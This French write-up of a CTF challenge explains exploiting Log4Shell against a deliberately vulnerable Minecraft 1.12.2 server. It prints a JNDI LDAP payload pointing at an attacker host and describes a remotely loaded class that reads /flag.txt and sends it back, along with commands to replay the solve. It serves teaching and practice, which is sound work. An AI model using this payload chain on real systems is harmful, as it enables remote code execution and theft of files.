# SilentChunk — write-up

**Catégorie** : Realist · **Points** : 400 · **Type** : serveur partagé (une seule instance pour tout le CTF).

Serveur Minecraft Java **1.12.2** en TCP brut sur `25565`, tournant sur un JRE **1.8.0_492**.
L'énoncé (« ce serveur tourne depuis longtemps, il a pas mal de poussière… le flag est à la
racine de l'arbre ») pointe vers **Log4Shell (CVE-2021-44228)** : Minecraft 1.12.2 embarque
`log4j-core 2.8.1`, et log4j logge le chat des joueurs. « La racine de l'arbre » est un double
sens : le flag est le fichier `/flag.txt`, **à la racine du système de fichiers** (l'arbre),
pas dans le monde Minecraft.

## Lancer le challenge

```sh
docker compose up --build
```

Serveur Minecraft 1.12.2 sur `localhost:25565` ; le flag est `flag.txt`, monté à la racine du
conteneur (`/flag.txt`). Le jar officiel du serveur est téléchargé chez Mojang pendant le build.

## Chaîne de résolution

1. Se connecter au serveur (mode hors-ligne, `online-mode=false` → n'importe quel pseudo, pas
   de compte Mojang). N'importe quel client 1.12.2 convient ; `solve/solve.py` implémente un
   client minimal (protocole 340) sans dépendance.
2. Envoyer dans le chat une chaîne JNDI pointant vers un serveur LDAP contrôlé par l'attaquant,
   p. ex. `${jndi:ldap://<IP-publique-attaquant>:1389/x}`.
3. log4j résout la lookup, interroge le LDAP, reçoit une *reference* qui désigne une classe
   Java à charger depuis un serveur HTTP de l'attaquant. Le JRE est volontairement lancé avec
   `-Dcom.sun.jndi.ldap.object.trustURLCodebase=true` (sinon 8u191+ refuserait le codebase
   distant) : le serveur télécharge et exécute `Exploit.class`.
4. Le serveur tourne sous un `SecurityManager` (`java.policy`). La politique **n'accorde pas**
   la lecture de `/flag.txt`, mais accorde l'exécution de `/bin/cat` : `Exploit` lit le flag
   via un process fils `cat /flag.txt` et le renvoie à l'attaquant (sur le HTTP de chargement,
   via `getProtectionDomain().getCodeSource()` — aucune IP en dur).

Le flag est au format `pyr-ctf{...}` (contenu dans `flag.txt`, sensible).

## Rejouer le solve

```sh
docker compose up -d --build          # serveur sur localhost:25565, flag = ./flag.txt
cd solve
# compiler l'exploit (tout JDK 8 ; ici l'image de base du challenge sert de javac) :
docker run --rm -v "$PWD":/src -w /src eclipse-temurin:8u492-b09-jdk-noble \
    javac -source 8 -target 8 Exploit.java
# l'attaquant et la cible doivent se voir en réseau ; en local on les met sur le même
# réseau docker et on passe le nom du conteneur attaquant comme « callback » :
docker run --rm --network <reseau_compose> -v "$PWD":/s:ro python:3.12-slim \
    python3 -I /s/solve.py <conteneur_serveur> 25565 <conteneur_attaquant>
# -> affiche le flag lu dans /flag.txt
```

Pendant le CTF, l'attaquant (joueur) a besoin d'une IP publique joignable *depuis* le serveur
pour ses ports LDAP (1389) et HTTP (8000) — c'est le modèle classique Log4Shell.

## Remarques

- Le `SecurityManager` bloque la lecture directe de `/flag.txt`, l'exec de `/bin/sh` et
  `setSecurityManager(null)` ; le chemin prévu (exec `/bin/cat`) fonctionne.
- Sans `trustURLCodebase=true`, le LDAP est bien interrogé mais aucune classe n'est chargée :
  c'est cette option qui ouvre la RCE.
- Le chat est diffusé à tous (vanilla) : un joueur connecté voyait les payloads des autres.
- La lookup JNDI tourne sur le thread serveur : chaque exploit gèle le serveur ~4 s pour tout le
  monde (`Can't keep up`). Le monde est remis à zéro à chaque démarrage.
